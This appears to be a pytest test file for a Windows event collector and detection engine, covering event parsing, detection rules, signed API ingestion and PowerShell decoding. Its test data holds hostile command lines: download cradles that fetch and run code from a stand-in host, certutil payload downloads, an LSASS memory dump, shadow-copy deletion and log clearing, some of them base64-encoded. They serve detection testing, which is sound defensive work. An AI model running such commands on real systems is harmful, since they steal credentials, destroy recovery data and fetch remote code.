"""H3.2 Windows collector: event parsing, noise filtering, Windows rules, API flow and Key facts."""
import importlib.util
import json
import secrets
import time
import uuid
from datetime import datetime, timedelta, timezone
from pathlib import Path

import pytest

from backend.detections import engine
from backend.detections.rules import PRIVILEGED_ROLE_GRANTED, RULES, WINDOWS_RULES

_ROOT = Path(__file__).resolve().parents[1]
_SPEC = importlib.util.spec_from_file_location("windows_collector", _ROOT / "tools" / "collector" / "windows_collector.py")
collector = importlib.util.module_from_spec(_SPEC)
_SPEC.loader.exec_module(collector)
SAMPLE = _ROOT / "tests" / "fixtures" / "windows_events_sample.xml"


def _all():
    events = []
    for info, data in collector.parse_xml(SAMPLE.read_text()):
        body = collector.build_event(info, data)
        if body:
            events.append(body)
    return events


def _by_record(record_id):
    return next(e for e in _all() if e["source_payload"]["source_fields"]["winlog.record_id"] == record_id)


def _context(event):
    payload = dict(event["source_payload"])
    return {"payload": {**payload, "extensions": {"source_fields": payload.pop("source_fields")}}}


def _fired(event):
    return {rule.rule_id for rule in RULES if engine.evaluate(rule, _context(event))[0]}


def test_parse_reads_system_eventdata_and_userdata():
    events = collector.parse_xml(SAMPLE.read_text())
    assert len(events) == 29
    info, data = events[1]
    assert info == {"event_id": 4624, "channel": "Security", "computer": "WIN10-LAB", "record_id": 1002,
                    "time": "2026-12-16T10:00:02.1234567Z", "provider": "Microsoft-Windows-Security-Auditing"}
    assert data["LogonType"] == "10" and data["IpAddress"] == "192.168.56.20"
    cleared = next(d for i, d in events if i["event_id"] == 1102)
    assert cleared["SubjectUserName"] == "administrator"


def test_xml_with_doctype_is_refused():
    with pytest.raises(ValueError):
        collector.parse_xml('<!DOCTYPE x [<!ENTITY a "b">]><Event/>')


def test_empty_output_is_no_events():
    assert collector.parse_xml("") == []


def test_noise_is_skipped():
    records = {e["source_payload"]["source_fields"]["winlog.record_id"] for e in _all()}
    assert 1001 not in records  # SYSTEM service logon
    assert 9010 not in records  # loopback connection
    assert len(records) == 27


def test_submission_envelope():
    event = _by_record(1002)
    assert event["idempotency_key"] == "win-WIN10-LAB-security-1002"
    assert event["event_time"] == "2026-12-16T10:00:02.123Z" and event["time_quality"] == "source"
    keys = [e["idempotency_key"] for e in _all()]
    assert len(keys) == len(set(keys))


def test_rdp_logon_fields():
    fields = _by_record(1002)["source_payload"]["source_fields"]
    assert fields["user.name"] == "labadmin" and fields["source.ip"] == "192.168.56.20"
    assert fields["auth.method"] == "remote desktop (RDP)" and fields["winlog.logon.type"] == 10
    assert fields["source.port"] == 50112 and fields["privilege.elevated"] is True


def test_failed_logon_reason():
    wrong = _by_record(1003)["source_payload"]
    assert wrong["outcome"] == "failure" and wrong["source_fields"]["auth.failure_reason"] == "wrong password"
    assert wrong["source_fields"]["source.workstation"] == "kali"
    assert _by_record(1008)["source_payload"]["source_fields"]["auth.failure_reason"] == "account does not exist"


def test_sysmon_process_fields_and_hashes():
    fields = _by_record(9002)["source_payload"]["source_fields"]
    assert fields["process.name"] == "powershell.exe" and fields["process.parent.name"] == "WINWORD.EXE"
    assert fields["process.hash.sha256"] == "ab" * 32 and fields["process.hash.md5"] == "0123456789abcdef0123456789abcdef"
    assert fields["user.name"] == "labadmin" and fields["user.domain"] == "WIN10-LAB"
    assert fields["process.integrity"] == "medium"


def test_4688_hex_pids_and_integrity():
    fields = _by_record(1015)["source_payload"]["source_fields"]
    assert fields["process.pid"] == 0x1A2C and fields["process.parent.pid"] == 0x1B30
    assert fields["process.integrity"] == "high" and fields["user.name"] == "administrator"


def test_group_membership_member_names():
    admin = _by_record(1012)["source_payload"]
    assert admin["activity"] == "privileged_role_granted" and admin["source_fields"]["group.name"] == "Administrators"
    assert _by_record(1013)["source_payload"]["source_fields"]["user.target.name"] == "Jane Doe, Ops"


def test_scheduled_task_command_is_extracted():
    fields = _by_record(1014)["source_payload"]["source_fields"]
    assert fields["process.command_line"].startswith('powershell.exe -w hidden -c "iex (New-Object Net.WebClient)')


EXPECTED = {
    # the download hidden inside -EncodedCommand is decoded by the engine, so the cradle rule fires too
    9002: {"drl_sentinel_win_encoded_powershell", "drl_sentinel_win_office_spawns_shell", "drl_sentinel_win_download_cradle"},
    9003: {"drl_sentinel_win_download_cradle"},
    9004: {"drl_sentinel_win_lolbin_download"},
    9005: {"drl_sentinel_win_exec_from_public_folder"},
    9006: {"drl_sentinel_win_credential_dump"},
    9007: {"drl_sentinel_win_inhibit_recovery"},
    9008: {"drl_sentinel_win_log_cleared"},
    1016: {"drl_sentinel_win_log_cleared"},
    5002: {"drl_sentinel_win_log_cleared"},
    5001: {"drl_sentinel_win_service_installed", "drl_sentinel_win_encoded_powershell", "drl_sentinel_win_download_cradle"},
    1014: {"drl_sentinel_win_scheduled_task_created", "drl_sentinel_win_download_cradle"},
    1011: {"drl_sentinel_win_account_created"},
    1012: {PRIVILEGED_ROLE_GRANTED.rule_id},
    9101: {"drl_sentinel_win_defender_detection"},
    9001: set(), 1002: set(), 1009: set(), 1010: set(), 1013: set(), 1015: {"drl_sentinel_recon_commands"},  # whoami /priv
    9009: set(),
}


@pytest.mark.parametrize("record_id", sorted(EXPECTED))
def test_rules_fire_exactly_as_expected(record_id):
    own = {rule_id for rule_id in _fired(_by_record(record_id)) if not rule_id.startswith("drl_sigma_")}
    assert own == EXPECTED[record_id]  # SENTINEL's own rules; imported Sigma rules are tested in test_sigma.py


def test_source_severity_never_triggers_the_generic_high_rule():
    assert all(e["source_payload"]["severity"] in ("info", "low", "medium") for e in _all())


def test_every_windows_rule_fires_on_the_sample_and_has_mitre():
    fired = set().union(*(_fired(e) for e in _all()))
    for rule in WINDOWS_RULES:
        assert rule.rule_id in fired, rule.rule_id
        assert rule.mitre


def _process(command, name="cmd.exe", parent="explorer.exe", exe=None):
    return {"source_payload": {"category": "process", "activity": "process_started", "summary": "x", "source_fields": {
        "process.command_line": command, "process.name": name, "process.parent.name": parent,
        "process.executable": exe or f"C:\\Windows\\System32\\{name}"}}}


@pytest.mark.parametrize("command", [
    "powershell.exe -ExecutionPolicy Bypass -File C:\\scripts\\backup.ps1",
    "powershell -c Get-Process | Sort-Object CPU",
    "powershell -c Invoke-WebRequest https://example.com/file.zip -OutFile file.zip",
    "certutil -hashfile setup.exe SHA256",
    "vssadmin list shadows",
    "wevtutil qe Security /c:5 /rd:true /f:text",
    "rundll32.exe shell32.dll,Control_RunDLL",
    "reg save hklm\\software\\vendor backup.hiv",
])
def test_benign_windows_commands_stay_quiet(command):
    assert not (_fired(_process(command)) & {r.rule_id for r in WINDOWS_RULES})


def test_office_opening_another_office_file_is_quiet():
    event = _process("EXCEL.EXE /x book.xlsx", name="EXCEL.EXE", parent="WINWORD.EXE")
    assert not _fired(event) & {r.rule_id for r in WINDOWS_RULES}


def test_sender_requires_https_over_the_network(tmp_path):
    from cryptography.hazmat.primitives import serialization
    from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
    key = tmp_path / "k.pem"
    key.write_bytes(Ed25519PrivateKey.generate().private_bytes(
        serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8, serialization.NoEncryption()))
    key.chmod(0o600)
    with pytest.raises(SystemExit):
        collector.Sender("http://192.168.56.10:8000", "tenant_default", "wlk_" + "0" * 32, str(key))
    collector.Sender("http://127.0.0.1:8000", "tenant_default", "wlk_" + "0" * 32, str(key))
    collector.Sender("https://192.168.56.10:8443", "tenant_default", "wlk_" + "0" * 32, str(key))


def test_read_after_builds_a_filtered_query(monkeypatch):
    calls = []
    monkeypatch.setattr(collector, "wevtutil", lambda *args: calls.append(args) or "")
    assert collector.read_after("Security", 1234) == []
    query = next(a for a in calls[0] if a.startswith("/q:"))
    assert query.startswith("/q:*[System[EventRecordID>1234 and (EventID=4624 or ")


# --- through the API: signed ingestion -> detection (incl. behaviour rules) -> Key facts -----------
def test_windows_events_through_the_api(api_env, tmp_path):
    from cryptography.hazmat.primitives.serialization import load_pem_private_key
    from test_api_security import auth
    from test_behavior_detection import _alerts
    from test_behavior_detection import collector as ssh_collector

    from backend.events.workloads import issue_workload_key

    client, token, _ = api_env
    key_file = tmp_path / "windows.pem"
    credential = issue_workload_key(tenant_id="tenant_default", source_id="windows-eventlog",
                                    source_instance_id="WIN10-LAB", connector_id="windows-eventlog",
                                    product="windows", private_key_file=key_file, expires_in_days=1)
    key = load_pem_private_key(key_file.read_bytes(), password=None)
    path = "/api/v1/tenants/tenant_default/events"
    start = datetime.now(timezone.utc) - timedelta(minutes=5)
    matched = set()
    for index, event in enumerate(_all()):
        when = (start + timedelta(seconds=index * 5)).isoformat(timespec="milliseconds").replace("+00:00", "Z")
        event = {**event, "event_time": when, "idempotency_key": event["idempotency_key"] + uuid.uuid4().hex[:6]}
        raw = json.dumps(event, sort_keys=True, separators=(",", ":")).encode()
        timestamp, nonce = str(int(time.time())), secrets.token_hex(16)
        response = client.post(path, content=raw, headers={
            "Content-Type": "application/json", "X-Sentinel-Key-Id": credential["key_id"],
            "X-Sentinel-Timestamp": timestamp, "X-Sentinel-Nonce": nonce,
            "X-Sentinel-Signature": key.sign(ssh_collector.signing_message(path, timestamp, nonce, raw)).hex()})
        assert response.status_code == 202, response.text
        matched |= set(response.json()["detection"]["matched_rule_ids"])
    for rule in WINDOWS_RULES:
        assert rule.rule_id in matched, rule.rule_id
    # behaviour rules work on Windows logons unchanged
    assert {"drl_sentinel_auth_bruteforce_source", "drl_sentinel_auth_success_after_failures"} <= matched

    alert = _alerts(client, token, "drl_sentinel_auth_success_after_failures")[0]
    facts = client.get(f"/api/v1/tenants/tenant_default/context/alerts/{alert['alert_id']}", headers=auth(token("subject-a")))
    assert facts.status_code == 200, facts.text
    facts = facts.json()
    assert facts["source"]["ip"] == "192.168.56.66" and facts["source"]["workstation"] == "kali"
    assert facts["how"]["method"] == "network (file share, remote tool)"

    alert = _alerts(client, token, "drl_sentinel_win_credential_dump")[0]
    program = client.get(f"/api/v1/tenants/tenant_default/context/alerts/{alert['alert_id']}",
                         headers=auth(token("subject-a"))).json()["process"]
    assert program["integrity"] == "high" and program["sha256"] == "ab" * 32 and program["parent"]["name"] == "cmd.exe"


# --- key made on the collector's machine: only the public half is registered ----------------------
def test_register_public_key_only_and_sign_with_the_remote_private_key(api_env, tmp_path):
    from cryptography.hazmat.primitives import serialization
    from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
    from test_behavior_detection import collector as ssh_collector

    from backend.events.workloads import issue_workload_key

    client, _token, _ = api_env
    remote = Ed25519PrivateKey.generate()  # stays on "Windows"
    public_pem = remote.public_key().public_bytes(serialization.Encoding.PEM,
                                                  serialization.PublicFormat.SubjectPublicKeyInfo).decode()
    result = issue_workload_key(tenant_id="tenant_default", source_id="windows-eventlog", source_instance_id="WIN10-B",
                                connector_id="windows-eventlog", product="windows", public_key_pem=public_pem)
    assert "private_key_file" not in result and result["public_key_only"] == "true"
    assert not [p for p in tmp_path.rglob("*") if p.suffix in (".pem", ".key")]
    event = _all()[0]
    raw = json.dumps(event, sort_keys=True, separators=(",", ":")).encode()
    path, timestamp, nonce = "/api/v1/tenants/tenant_default/events", str(int(time.time())), secrets.token_hex(16)
    response = client.post(path, content=raw, headers={
        "Content-Type": "application/json", "X-Sentinel-Key-Id": result["key_id"], "X-Sentinel-Timestamp": timestamp,
        "X-Sentinel-Nonce": nonce, "X-Sentinel-Signature": remote.sign(ssh_collector.signing_message(path, timestamp, nonce, raw)).hex()})
    assert response.status_code == 202, response.text


@pytest.mark.parametrize("bad", [
    "not a key",
    "-----BEGIN " + "PRIVATE KEY-----\n(dummy: a private-key PEM header must be refused)\n-----END " + "PRIVATE KEY-----\n",
    "-----BEGIN PUBLIC KEY-----\nMFkwEwYHKoZIzj0CAQYIKoZIzj0DAQcDQgAE\n-----END PUBLIC KEY-----\n",
])
def test_bad_public_keys_are_refused(bad):
    from backend.events.workloads import load_public_key
    with pytest.raises(ValueError):
        load_public_key(bad)


def test_ec_public_key_is_refused():
    from cryptography.hazmat.primitives import serialization
    from cryptography.hazmat.primitives.asymmetric import ec

    from backend.events.workloads import load_public_key
    pem = ec.generate_private_key(ec.SECP256R1()).public_key().public_bytes(
        serialization.Encoding.PEM, serialization.PublicFormat.SubjectPublicKeyInfo)
    with pytest.raises(ValueError, match="Ed25519"):
        load_public_key(pem)


def test_rotating_log(tmp_path):
    log = collector.RotatingLog(tmp_path / "c.log", max_bytes=100)
    for _ in range(10):
        log.write("accepted  something happened here\n")
    log.flush()
    assert (tmp_path / "c.log.1").exists() and (tmp_path / "c.log").stat().st_size <= 200
    assert (tmp_path / "c.log").read_text().split(" ", 2)[2].startswith("accepted")


# --- Key facts: encoded PowerShell is decoded as text (never run) -----------------------------------
def _encode(text):
    import base64
    return base64.b64encode(text.encode("utf-16-le")).decode()


@pytest.mark.parametrize("command,expected,warnings", [
    (f"powershell.exe -NoProfile -EncodedCommand {_encode(chr(87) + 'rite-Output hi')}", "Write-Output hi", ["tries to stay hidden or skip safety settings"]),
    (f"pwsh -e {_encode('IEX (New-Object Net.WebClient).DownloadString(\"http://x.example/a\")')}",
     'IEX (New-Object Net.WebClient).DownloadString("http://x.example/a")',
     ["downloads from the internet", "runs text as code (Invoke-Expression)"]),
    (f"powershell /enc {_encode('powershell -enc ' + _encode('whoami'))}", None, ["contains another encoded layer"]),
    (f"powershell -ec {_encode('Set-MpPreference -DisableRealtimeMonitoring $true')}", None, ["tampers with antivirus"]),
])
def test_decode_powershell(command, expected, warnings):
    from backend.context.service import decode_powershell
    decoded = decode_powershell(command)
    assert decoded is not None
    if expected:
        assert decoded["text"] == expected
    assert decoded["warnings"] == warnings
    assert decoded["encoding"].startswith("base64 of UTF-16LE")


@pytest.mark.parametrize("command", [
    None, 42, "powershell -c Get-Process", "powershell -enc !!!!!!!!notbase64!!!!!!!", "cmd /c echo -enc AAAAAAAAAAAAAAAAAAAA",
    "powershell -enc " + "A" * 40,  # decodes to NUL bytes: not text
])
def test_decode_powershell_ignores_non_encoded_or_binary(command):
    from backend.context.service import decode_powershell
    assert decode_powershell(command) is None


def test_decode_powershell_is_bounded_and_strips_control_characters():
    from backend.context.service import decode_powershell
    long = decode_powershell("powershell -enc " + _encode("Write-Output '" + "x" * 5000 + "'"))
    assert long["truncated"] is True and len(long["text"]) == 4000
    ansi = decode_powershell("powershell -enc " + _encode("Write-Output 'a\x1b[2Jb'"))
    assert "\x1b" not in ansi["text"]


def test_key_facts_show_the_decoded_command(api_env, tmp_path):
    from test_api_security import auth
    from test_behavior_detection import _alerts
    test_windows_events_through_the_api(api_env, tmp_path)
    client, token, _ = api_env
    alerts = _alerts(client, token, "drl_sentinel_win_encoded_powershell")
    decoded = [client.get(f"/api/v1/tenants/tenant_default/context/alerts/{a['alert_id']}",
                          headers=auth(token("subject-a"))).json()["process"]["decoded_command"] for a in alerts]
    assert {d["text"] for d in decoded} == {"IEX (New-Object Net.WebClient)"}  # Sysmon event and the 7045 service
    assert all("runs text as code (Invoke-Expression)" in d["warnings"] for d in decoded)


# --- live-test findings: self-traffic feedback loop, Defender detections, hidden commands --------------
_NS = "http://schemas.microsoft.com/win/2004/08/events/event"


def _xml(channel, event_id, record, data, provider="Microsoft-Windows-Sysmon"):
    from xml.sax.saxutils import escape
    items = "".join(f"<Data Name='{k}'>{escape(v)}</Data>" for k, v in data.items())
    return (f"<Event xmlns='{_NS}'><System><Provider Name='{provider}'/><EventID>{event_id}</EventID>"
            f"<TimeCreated SystemTime='2026-12-16T07:30:00.0000000Z'/><EventRecordID>{record}</EventRecordID>"
            f"<Channel>{channel}</Channel><Computer>DESKTOP-75ML2UA</Computer></System><EventData>{items}</EventData></Event>")


def _sysmon3(record, image, destination, port):
    return _xml("Microsoft-Windows-Sysmon/Operational", 3, record, {
        "Image": image, "User": "NT AUTHORITY\\SYSTEM", "Protocol": "tcp", "Initiated": "true",
        "SourceIp": "192.168.159.143", "SourcePort": "50000", "DestinationIp": destination, "DestinationPort": str(port),
        "DestinationHostname": "-", "ProcessId": "4242"})


def test_collector_does_not_report_its_own_uploads(monkeypatch):
    monkeypatch.setattr(collector, "SELF_ENDPOINTS", set())
    collector.remember_self("https://192.168.159.142:8443")
    venv_python = "C:\\ProgramData\\SentinelAI\\venv\\Scripts\\python.exe"
    base_python = "C:\\Program Files\\Python313\\python.exe"
    events = collector.parse_xml(_sysmon3(1, venv_python, "192.168.159.142", 8443) + _sysmon3(2, base_python, "192.168.159.142", 8443)
                                 + _sysmon3(3, base_python, "203.0.113.66", 443)            # python elsewhere: reported
                                 + _sysmon3(4, "C:\\Users\\Public\\x.exe", "192.168.159.142", 8443)  # other program: reported
                                 + _sysmon3(5, base_python, "192.168.159.142", 22))        # other port: reported
    sent = [collector.build_event(i, d) for i, d in events]
    assert [e is None for e in sent] == [True, True, False, False, False]


def test_defender_detection_is_collected_and_alerts():
    data = {"Threat Name": "Trojan:Win32/Ceprolad.A", "Severity Name": "Severe", "Category Name": "Trojan",
            "Path": "CmdLine:_C:\\Windows\\System32\\certutil.exe -urlcache -split -f http://192.168.159.145:8000/payload.ps1 C:\\Users\\Public\\lab-download.txt",
            "Detection User": "DESKTOP-75ML2UA\\niksj", "Process Name": "Unknown", "Action Name": "Not Applicable",
            "Source Name": "Real-Time Protection"}
    xml = _xml(collector.DEFENDER, 1116, 77, data, provider="Microsoft-Windows-Windows Defender")
    xml += _xml(collector.DEFENDER, 1117, 78, {**data, "Action Name": "Quarantine"}, provider="Microsoft-Windows-Windows Defender")
    detected, acted = [collector.build_event(i, d) for i, d in collector.parse_xml(xml)]
    assert detected["source_payload"]["activity"] == "malware_detected"
    fields = detected["source_payload"]["source_fields"]
    assert fields["threat.name"] == "Trojan:Win32/Ceprolad.A" and fields["user.name"] == "niksj"
    assert fields["process.command_line"].startswith("C:\\Windows\\System32\\certutil.exe -urlcache")
    assert "Severe" in detected["source_payload"]["summary"] and "certutil" in detected["source_payload"]["summary"]
    assert acted["source_payload"]["activity"] == "malware_action_taken" and acted["source_payload"]["source_fields"]["antivirus.action"] == "Quarantine"
    assert "drl_sentinel_win_defender_detection" in _fired(detected)
    assert "drl_sentinel_win_defender_detection" not in _fired(acted)  # one alert per threat, not two


@pytest.mark.parametrize("hidden", [
    "vssadmin delete shadows /all /quiet", "wevtutil cl Security",
    "rundll32.exe C:\\windows\\System32\\comsvcs.dll, MiniDump 624 C:\\x.dmp full",
    "certutil -urlcache -split -f http://203.0.113.66/a.exe a.exe",
])
def test_commands_hidden_in_encoded_powershell_are_detected(hidden):
    import base64
    command = "powershell.exe -enc " + base64.b64encode(hidden.encode("utf-16-le")).decode()
    fired = _fired(_process(command, name="powershell.exe"))
    assert "drl_sentinel_win_encoded_powershell" in fired and len(fired & {r.rule_id for r in WINDOWS_RULES}) >= 2, fired
